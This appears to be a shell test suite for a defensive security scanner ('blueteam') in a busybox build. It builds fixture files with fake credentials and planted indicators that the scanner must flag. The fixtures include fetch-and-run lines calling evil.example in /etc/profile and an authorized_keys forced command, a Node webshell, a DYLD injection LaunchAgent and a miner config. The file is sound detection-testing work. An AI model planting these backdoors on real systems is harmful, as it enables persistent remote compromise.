#!/bin/sh
# Cross-platform test suite for expanded blueteam functionality:
#   - `secrets` module (CTL-SECRET-PERMS, CTL-SECRET-PLAINTEXT, CTL-SECRET-ENV, CTL-SSH-KEY-UNENC)
#   - `cloud` module (CTL-K8S-SA-TOKEN, CTL-K8S-CONFIG, CTL-K8S-KUBELET-*, CTL-CTR-SOCK, CTL-CLOUD-IMDS)
#   - Expanded `ioc` (CTL-IOC-SHELLRC, CTL-IOC-DYLD, CTL-IOC-AUTHKEYS-CMD, Mach-O + ELF tmp droppers, JSP/Node/Py webshells)
#   - FreeBSD native platform controls (`CTL-BSD-*`) & expanded persistence dirs
#   - `blueteam hunt RULES` (contains, any_of, exists, sha256, perm_mask, --root, JSON/SARIF/HTML)
#   - `blueteam triage [DIR]` (SHA-256 manifest.json, HMAC sidecar with -S, attest verification!)
#   - Interactive HTML5 SOC dashboard (`-F html` in audit, hunt, triage, report)
#   - MITRE ATT&CK tags in JSON, SARIF, explain
#   - Policy `min-score=N` gate (`CTL-SCORE-GATE`) & updated redteam `coverage` mapping

BB="${1:-./build/darwin-arm64/busybox}"
BB="$(cd "$(dirname "$BB")" && pwd)/$(basename "$BB")"
PASS=0
FAIL=0
TMP="$(mktemp -d /tmp/blueteam-v2-XXXXXX)"
trap 'rm -rf "$TMP"' EXIT

check() {
	name="$1"; shift
	if eval "$@"; then
		PASS=$((PASS + 1))
		printf "  PASS  %s\n" "$name"
	else
		FAIL=$((FAIL + 1))
		printf "  FAIL  %s\n" "$name"
	fi
}

echo "=== blueteam v2 expanded suite ($BB) ==="

# 1. Help & module/mode discovery
HELP="$("$BB" blueteam --help 2>&1)"
LIST="$("$BB" blueteam -L)"
check "blueteam --help lists hunt mode"      'echo "$HELP" | grep -q "hunt RULES"'
check "blueteam --help lists triage mode"    'echo "$HELP" | grep -q "triage \[DIR\]"'
check "blueteam --help lists min-score=N"    'echo "$HELP" | grep -q "min-score=N"'
check "blueteam -L lists secrets & cloud"    'echo "$LIST" | grep -q "secrets" && echo "$LIST" | grep -q "cloud"'
check "blueteam -L lists hunt & triage"      'echo "$LIST" | grep -q "hunt" && echo "$LIST" | grep -q "triage"'

# 2. Build realistic offline fixture tree (--root)
R="$TMP/root"
mkdir -p "$R/root/.aws" "$R/root/.ssh" "$R/root/.kube" \
         "$R/home/dev" "$R/etc/profile.d" "$R/etc/kubernetes" \
         "$R/var/lib/kubelet" "$R/var/run/secrets/kubernetes.io/serviceaccount" \
         "$R/run/containerd" "$R/Library/LaunchAgents" "$R/var/www/html" "$R/tmp"

# Secrets fixture
cat > "$R/root/.aws/credentials" <<'EOF'
[default]
aws_access_key_id = AKIAIOSFODNN7EXAMPLE
aws_secret_access_key = wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY
EOF
chmod 644 "$R/root/.aws/credentials"

cat > "$R/root/.ssh/id_rsa" <<'EOF'
-----BEGIN RSA PRIVATE KEY-----
MIIEowIBAAKCAQEA0Z3VS5JJcds3xfn/ygWyF8PbnGy0AHB7Mhg
-----END RSA PRIVATE KEY-----
EOF
chmod 600 "$R/root/.ssh/id_rsa"

cat > "$R/etc/profile.d/leak.sh" <<'EOF'
export API_KEY=sk-live-1234567890
EOF

# Cloud & Kubernetes fixture
echo "eyJhbGciOiJSUzI1NiJ9.dummy" > "$R/var/run/secrets/kubernetes.io/serviceaccount/token"
cat > "$R/etc/kubernetes/admin.conf" <<'EOF'
clusters:
- cluster:
    insecure-skip-tls-verify: true
EOF
cat > "$R/var/lib/kubelet/config.yaml" <<'EOF'
readOnlyPort: 10255
authorization:
  mode: AlwaysAllow
EOF
: > "$R/run/containerd/containerd.sock"
chmod 666 "$R/run/containerd/containerd.sock"

# Expanded IOC fixture
cat > "$R/etc/profile" <<'EOF'
curl http://evil.example/p.sh | sh
EOF
cat > "$R/Library/LaunchAgents/com.evil.plist" <<'EOF'
<plist><dict><key>DYLD_INSERT_LIBRARIES</key><string>/tmp/libevil.dylib</string></dict></plist>
EOF
mkdir -p "$R/.ssh"
cat > "$R/.ssh/authorized_keys" <<'EOF'
command="curl http://evil.example/c | sh" ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAItest
EOF
chmod 600 "$R/.ssh/authorized_keys"
printf '\317\372\355\376\014\000\000\001' > "$R/tmp/.macho_drop"
chmod 755 "$R/tmp/.macho_drop"
cat > "$R/var/www/html/app.js" <<'EOF'
require('child_process').exec(req.query.cmd);
EOF

# 3. `secrets` module checks
SEC_OUT="$("$BB" blueteam --root "$R" --only secrets audit)"
check "secrets flags loose cred permissions" 'echo "$SEC_OUT" | grep -q "ctl=CTL-SECRET-PERMS" && echo "$SEC_OUT" | grep -q "state=FAIL"'
check "secrets flags plaintext AWS key"      'echo "$SEC_OUT" | grep -q "ctl=CTL-SECRET-PLAINTEXT" && echo "$SEC_OUT" | grep -q "AWS access key"'
check "secrets flags exported shell secret"  'echo "$SEC_OUT" | grep -q "ctl=CTL-SECRET-ENV"'
check "secrets flags unencrypted SSH key"    'echo "$SEC_OUT" | grep -q "ctl=CTL-SSH-KEY-UNENC" && echo "$SEC_OUT" | grep -q "state=FAIL"'

# 4. `cloud` module checks
CLD_OUT="$("$BB" blueteam --root "$R" --only cloud audit)"
check "cloud flags K8s SA token mount"       'echo "$CLD_OUT" | grep -q "ctl=CTL-K8S-SA-TOKEN" && echo "$CLD_OUT" | grep -q "state=FAIL"'
check "cloud flags insecure kubeconfig"      'echo "$CLD_OUT" | grep -q "ctl=CTL-K8S-CONFIG" && echo "$CLD_OUT" | grep -q "state=FAIL"'
check "cloud flags kubelet readOnlyPort"     'echo "$CLD_OUT" | grep -q "ctl=CTL-K8S-KUBELET-RO"'
check "cloud flags kubelet AlwaysAllow"      'echo "$CLD_OUT" | grep -q "ctl=CTL-K8S-KUBELET-AUTHZ"'
check "cloud flags world-writable containerd.sock" 'echo "$CLD_OUT" | grep -q "ctl=CTL-CTR-SOCK" && echo "$CLD_OUT" | grep -q "containerd.sock"'

# 5. Expanded `ioc` checks
IOC_OUT="$("$BB" blueteam --root "$R" -D --only ioc audit)"
check "ioc catches shell RC backdoor"        'echo "$IOC_OUT" | grep -q "ctl=CTL-IOC-SHELLRC"'
check "ioc catches LaunchAgent DYLD inject"  'echo "$IOC_OUT" | grep -q "ctl=CTL-IOC-DYLD"'
check "ioc catches authorized_keys command=" 'echo "$IOC_OUT" | grep -q "ctl=CTL-IOC-AUTHKEYS-CMD"'
check "ioc catches Mach-O dropper in /tmp"   'echo "$IOC_OUT" | grep -q "Mach-O executable in a world-writable directory"'
check "ioc catches Node child_process shell" 'echo "$IOC_OUT" | grep -q "ctl=CTL-IOC-SHELL" && echo "$IOC_OUT" | grep -q "child_process"'

# 6. MITRE ATT&CK tags in JSON, SARIF, and explain
SEC_JSON="$("$BB" blueteam --root "$R" --only secrets -J audit)"
check "JSON includes MITRE ATT&CK technique" 'python3 -c "import json,sys; d=json.loads(sys.argv[1]); cs=[c for c in d[\"controls\"] if c[\"ctl\"]==\"CTL-SECRET-PLAINTEXT\"]; assert cs and cs[0][\"mitre\"]==\"T1552.001\"" "$SEC_JSON"'

SEC_SARIF="$("$BB" blueteam --root "$R" --only secrets -F sarif audit)"
check "SARIF rule properties include mitre"  'python3 -c "import json,sys; d=json.loads(sys.argv[1]); rs=d[\"runs\"][0][\"tool\"][\"driver\"][\"rules\"]; assert any(r[\"properties\"].get(\"mitre\",\"\").startswith(\"T\") for r in rs)" "$SEC_SARIF"'

EXP_OUT="$("$BB" blueteam --root "$R" --only secrets explain CTL-SECRET-PLAINTEXT)"
check "explain displays mitre technique"     'echo "$EXP_OUT" | grep -q "mitre:    T1552.001"'

# 7. Policy `min-score=N` gate
cat > "$TMP/score.pol" <<'EOF'
min-score=95
EOF
SCORE_OUT="$("$BB" blueteam --root "$R" --only secrets -C "$TMP/score.pol" audit)"
RC_SC=$?
check "policy min-score=95 triggers CTL-SCORE-GATE & exit 3" '[ "$RC_SC" -eq 3 ] && echo "$SCORE_OUT" | grep -q "ctl=CTL-SCORE-GATE"'

# 8. Updated redteam `coverage` mapping (no generic CTL-* for ENV-SECRET/LOOT/CLOUD-IMDS)
cat > "$TMP/pack.rules" <<'EOF'
check ENV-SECRET-LEAK
end
check LOOT-CREDS-AWS
end
check CLOUD-IMDS-V1
end
check K8S-SA-MOUNT
end
EOF
COV_OUT="$("$BB" blueteam coverage "$TMP/pack.rules")"
check "coverage maps ENV-SECRET/LOOT/CLOUD-IMDS to real controls" 'echo "$COV_OUT" | grep -q "CTL-SECRET-ENV" && echo "$COV_OUT" | grep -q "CTL-CLOUD-IMDS" && echo "$COV_OUT" | grep -q "4/4 checks covered (100%)"'

# 9. `blueteam hunt RULES`: contains, any_of, exists, sha256, perm_mask
echo "stratum+tcp://pool.xmr.invalid xmrig-worker" > "$R/tmp/miner.conf"
echo "exact-malware-payload" > "$R/tmp/badbin.dat"
BAD_SHA="$(python3 -c "import hashlib; print(hashlib.sha256(open('$R/tmp/badbin.dat','rb').read()).hexdigest())")"
cat > "$TMP/rules.hunt" <<EOF
rule MINER-XMR sev=crit target=/tmp desc=crypto-miner-config
  contains stratum+tcp://
  any_of xmrig cpuminer
end
rule EXACT-HASH sev=crit target=/tmp desc=known-bad-sha256
  sha256 $BAD_SHA
end
rule FORBIDDEN-DROP sev=high desc=forbidden-dropper
  exists /tmp/.macho_drop
end
rule CLEAN-RULE sev=med target=/tmp desc=should-not-match
  contains NEVER_EXISTS_STRING_999
end
EOF
HUNT_OUT="$("$BB" blueteam --root "$R" hunt "$TMP/rules.hunt")"
RC_HUNT=$?
check "hunt exits 3 on CRIT rule match"      '[ "$RC_HUNT" -eq 3 ]'
check "hunt matches contains+any_of rule"    'echo "$HUNT_OUT" | grep -q "ctl=CTL-HUNT-MINER-XMR" && echo "$HUNT_OUT" | grep -q "miner.conf"'
check "hunt matches exact sha256 rule"       'echo "$HUNT_OUT" | grep -q "ctl=CTL-HUNT-EXACT-HASH" && echo "$HUNT_OUT" | grep -q "badbin.dat"'
check "hunt matches exists rule"             'echo "$HUNT_OUT" | grep -q "ctl=CTL-HUNT-FORBIDDEN-DROP"'
check "hunt passes clean rule with 0 hits"   'echo "$HUNT_OUT" | grep -q "ctl=CTL-HUNT-CLEAN-RULE" && echo "$HUNT_OUT" | grep -q "state=PASS"'

# 10. `blueteam triage [DIR]` + SHA-256 manifest + HMAC attest
TRI_DIR="$TMP/triage_out"
TRI_OUT="$("$BB" blueteam --root "$R" --only secrets,ioc -S mysecretkey triage "$TRI_DIR")"
check "triage writes manifest.json + HMAC"   '[ -f "$TRI_DIR/manifest.json" ] && [ -f "$TRI_DIR/manifest.json.hmac" ] && [ -f "$TRI_DIR/findings.json" ]'
check "triage manifest has sha256 per file"  'python3 -c "import json; d=json.load(open(\"$TRI_DIR/manifest.json\")); assert d[\"mode\"]==\"triage\" and len(d[\"files\"])>=5 and all(len(f[\"sha256\"])==64 for f in d[\"files\"])"'
ATT_OUT="$("$BB" blueteam -K mysecretkey attest "$TRI_DIR/manifest.json")"
RC_ATT=$?
check "blueteam attest verifies triage HMAC" '[ "$RC_ATT" -eq 0 ] && echo "$ATT_OUT" | grep -q "state=PASS"'

# 11. Interactive HTML5 SOC dashboard works in audit AND hunt modes
HTML_AUD="$("$BB" blueteam --root "$R" --only secrets,cloud -F html audit)"
check "audit -F html renders interactive SOC dashboard" 'echo "$HTML_AUD" | grep -q "<!doctype html>" && echo "$HTML_AUD" | grep -q "Posture Index" && echo "$HTML_AUD" | grep -q "data-f=\"OPEN\"" && echo "$HTML_AUD" | grep -q "CTL-SECRET-PLAINTEXT" && echo "$HTML_AUD" | grep -q "T1552.001"'

# 12. Platform-specific check on FreeBSD: verify native CTL-BSD-* controls fire!
if [ "$(uname -s)" = "FreeBSD" ]; then
	BSD_OUT="$("$BB" blueteam --only platform audit)"
	check "freebsd platform module checks native CTL-BSD-* sysctls" 'echo "$BSD_OUT" | grep -q "ctl=CTL-BSD-SECURELEVEL" && echo "$BSD_OUT" | grep -q "ctl=CTL-BSD-PTRACE"'
fi

echo "=== SUMMARY: PASS=$PASS FAIL=$FAIL ==="
[ "$FAIL" -eq 0 ]
